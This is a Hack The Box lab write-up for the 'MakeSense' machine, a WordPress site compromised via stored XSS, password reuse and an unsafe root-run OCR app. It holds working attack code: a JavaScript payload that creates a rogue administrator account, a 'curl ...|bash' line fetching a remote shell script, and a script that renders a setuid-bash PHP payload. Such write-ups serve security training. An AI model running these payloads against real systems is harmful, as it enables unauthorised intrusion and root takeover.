---
title: "HTB MakeSense - Writeup"
date: 2026-12-02
summary: "WordPress stored XSS, password reuse and unsafe OCR output handling in a root-run PHP application."
category: "Hack The Box"
os: "Linux"
difficulty: "Medium"
tags: ["WordPress", "XSS", "Password Reuse", "OCR", "Privilege Escalation"]
status: "retired"
draft: false
---

![MakeSense machine icon](../../images/makesense/machine-icon.png)

## Enumeration

I started by checking the exposed services. SSH and HTTPS were open, while HTTP and port 8001 appeared filtered.

```text
PORT      STATE    SERVICE     VERSION
22/tcp    open     ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
<snip>
80/tcp    filtered http
443/tcp   open     ssl/http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
| ssl-cert: Subject: commonName=makesense.htb
| Not valid before: 2026-05-29T16:37:29
|_Not valid after: 2126-05-05T16:37:29
| tls-alpn:
|_ http/1.1
|_http-trane-info: Problem with XML parsing of /evox/about
|_ssl-date: TLS randomness does not represent time
|_http-title: Agency LLC
|_http-generator: WordPress 7.0
8001/tcp  filtered vcom-tunnel
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The certificate identified `makesense.htb`, and the HTTP generator pointed to WordPress. I followed up with directory enumeration.

```bash
ffuf -u https://makesense.htb/FUZZ -w raft-medium-directories.txt -fl 1
```

```text
<snip>
wp-includes             [Status: 301, Size: 322, Words: 20, Lines: 10, Duration: 212ms]
scripts                 [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 81ms]
wp-content              [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 109ms]
wp-admin                [Status: 301, Size: 319, Words: 20, Lines: 10, Duration: 112ms]
javascript              [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 76ms]
server-status           [Status: 403, Size: 279, Words: 20, Lines: 10, Duration: 90ms]
```

I also fuzzed `wp-includes` and `wp-content` to see whether there were any non-standard directories.

```bash
ffuf -u https://makesense.htb/wp-includes/FUZZ -w raft-medium-directories.txt -fl 1
ffuf -u https://makesense.htb/wp-content/FUZZ -w raft-medium-directories.txt -fl 1
```

The `wp-includes` scan did not lead to the eventual foothold. The `wp-content` scan was more interesting:

```text
<snip>
ai-models               [Status: 301, Size: 331, Words: 20, Lines: 10, Duration: 133ms]
plugins                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 242ms]
themes                  [Status: 301, Size: 328, Words: 20, Lines: 10, Duration: 139ms]
uploads                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 111ms]
database                [Status: 403, Size: 279, Words: 20, Lines: 10, Duration: 154ms]
upgrade                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 154ms]
```

The uploads directory contained WAV files, and `ai-models` contained a Whisper Tiny model, suggesting that the site processed audio. I moved on to the web application itself.

![WebAgency homepage](../../images/makesense/01-homepage.png)

Clicking **Get Started** brought me to a contact form with name, email, phone and message fields.

![Contact form](../../images/makesense/02-contact-form.png)

After submitting a message, the site displayed a processing notification alongside its confirmation message.

![Message processing notification](../../images/makesense/03-form-processing.png)

## Initial Access

### Contact form XSS

The processing notification made me wonder whether submitted content was being rendered by another browser session. I tested the form fields independently by assigning a different callback resource to each field. The email field enforced email formatting, so I left it as a valid email address.

![Testing the contact form fields](../../images/makesense/04-xss-testing.png)

The listener received an HTTP request for `/Message`, which identified the message field as the interesting input.

```text
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.26.68 - - [05/Jul/2026 13:58:31] code 404, message File not found
10.129.26.68 - - [05/Jul/2026 13:58:31] "GET /Message HTTP/1.1" 404 -
```

![HTTP callback from the message field](../../images/makesense/05-callback.png)

The callback alone did not establish which account was viewing the submitted data. I then tested whether the script ran in a WordPress administrator session. Directly obtaining the administrator password had not worked, so I focused on the administrator-only user creation workflow and its request nonce instead.

The script retrieved the user creation page, extracted its nonce and submitted the new account request in the context of the browser session. I was able to log into WordPress with the resulting account. The password is omitted here.
```javascript
(async () => {
  try {
    // Step 1: fetch the page that contains the nonce we need
    const res = await fetch('/wp-admin/user-new.php', {credentials: 'include'});
    const html = await res.text();

    // Step 2: extract the nonce from the HTML using regex
    const match = html.match(/id="_wpnonce_create-user"[^>]*value="([a-f0-9]+)"/);
    if (!match) return; // bail if nonce not found
    const nonce = match[1];

    // Step 3: build the POST body to create a new admin user
    const body = new URLSearchParams();
    body.set('action', 'createuser');
    body.set('_wpnonce_create-user', nonce);
    body.set('_wp_http_referer', '/wp-admin/user-new.php');
    body.set('user_login', 'pwn');
    body.set('email', 'pwn@makesense.htb');
    body.set('pass1', '<redacted>');
    body.set('pass1-text', '<redacted>');
    body.set('pass2', '<redacted>');
    body.set('pw_weak', '1');
    // pw_weak: '1' tells WP "yes, I know this password might be flagged as weak, let me use it anyway" (bypasses the weak-password warning)
    body.set('role', 'administrator');
    body.set('createuser', 'Add New User');

    // Step 4: fire the request, this happens inside the admin's session
    await fetch('/wp-admin/user-new.php', {
      method: 'POST',
      credentials: 'include',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: body.toString()
    });
  } catch (e) {}
})();
```

### WordPress theme editing

With access to the WordPress administrative interface, I looked at the `webagency` theme. Editing its `index.php` allowed me to confirm server-side command execution. The response to my identity check showed that PHP was running as `www-data`.

![Command execution as www-data](../../images/makesense/06-command-output.png)

I upgraded this access to a shell using a `shell.sh` file which we then upload using 
```
curl http://<IP>:<PORT>/shell.sh|bash
``` 

## Lateral Movement

The home directory contained a user called `walter`. Since I was running as `www-data`, I checked the WordPress configuration for credentials.

```bash
cat wp-config.php
```

```php
<?php
// SQLite database configuration
define( 'DB_DIR', __DIR__ . '/wp-content/database/' );
define( 'DB_FILE', '.ht.sqlite' );

// Dummy MySQL settings (required but not used with SQLite)
define( 'DB_NAME', 'wordpress' );
define( 'DB_USER', 'walter' );
define( 'DB_PASSWORD', '<redacted>' );
define( 'DB_HOST', 'localhost' );
define( 'DB_CHARSET', 'utf8' );
define( 'DB_COLLATE', '' );
<snip>
```

Despite the application using SQLite, the configuration still contained MySQL-style credentials. Reusing the stored password gave me access to `walter`, where I obtained the user flag.

## Privilege Escalation

### Internal OCR application

I checked running processes after switching to `walter`.

```bash
ps aux
```

```text
<snip>
root           1300   0.0   0.0       2800   1808 ?         Ss   17:41   0:00 /bin/sh -c /root/.scripts/start_ocr4.sh
root           1305   0.0   0.0       7340   3604 ?         S    17:41   0:08 /bin/bash /root/.scripts/start_ocr4.sh
root           1343   0.0   0.0       6104   1996 tty1      Ss+  17:41   0:00 /sbin/agetty -o -p -- \u --noclear - linux
root           1385   0.0   0.7     228488  30344 ?         S    17:41   0:00 php -S 127.0.0.1:8001 -t /root/ocr4/
<snip>
```

The PHP service was bound to localhost rather than listening on an externally accessible interface, consistent with the earlier scan. More importantly, it was running as root. I forwarded the port and opened the OCR interface in my browser.

![Internal OCR interface](../../images/makesense/07-ocr-interface.png)

The application converted drawings into text and allowed the recognized output to be saved to a file. However, the handwriting recognition was inaccurate.

![Inaccurate recognition and save functionality](../../images/makesense/08-ocr-result.png)

### Testing OCR output handling

Instead of drawing the payload manually and risking incorrect OCR recognition, I wrote a Python script using the Pillow library to generate an image containing the PHP payload. The script then encoded the generated PNG as a Base64 data URI, matching the format expected by the application.

```python
from PIL import Image, ImageDraw, ImageFont
import base64, os

def make_img(text, out):
    fonts = ["/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf",
             "/usr/share/fonts/truetype/liberation/LiberationMono-Regular.ttf"]
    font = next((ImageFont.truetype(f, 64) for f in fonts if os.path.exists(f)), None)
    if font is None:
        raise SystemExit("No monospace font found")
    dd = ImageDraw.Draw(Image.new("RGB", (10, 10)))
    bb = dd.textbbox((0, 0), text, font=font)
    W, H = bb[2] - bb[0] + 80, bb[3] - bb[1] + 80
    img = Image.new("RGB", (W, H), "white")
    ImageDraw.Draw(img).text((40 - bb[0], 40 - bb[1]), text, fill="black", font=font)
    img.save(out)
    return "data:image/png;base64," + base64.b64encode(open(out, "rb").read()).decode()

payload = "<?php system('chmod +s /bin/bash'); ?>"
print(make_img(payload, "/tmp/payload.png"))
```

```text
canvas_image: data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAABggA
<snip>
```

![Canvas image submission in browser developer tools](../../images/makesense/09-canvas-request.png)

Replacing the canvas image with the generated image resulted in the intended text being recognized by the application.

![OCR accurately recognizing the generated text](../../images/makesense/10-recognized-text.png)

### Unsafe file saving

The application accepted `.txt` files through the normal interface and rejected a `.php` extension there. The intercepted save request showed that the filename was supplied by the client. My notes record that a modified filename was accepted by the server.

![Modified save request and HTTP 200 response; authentication and session values redacted](../../images/makesense/11-save-request.png)

Now all we need to do for the payload to work is just call the file which was saved to `saved/result.php`  in the url and that should run the payload and all we need to do is run `/bin/bash -p`  and we get root shell

The server saved the recognized content in a location served by the root-run PHP application. The combination of controllable OCR output, inadequate server-side filename validation and execution within a privileged web root allowed the content to be executed as PHP. My notes record that this led to a root shell.
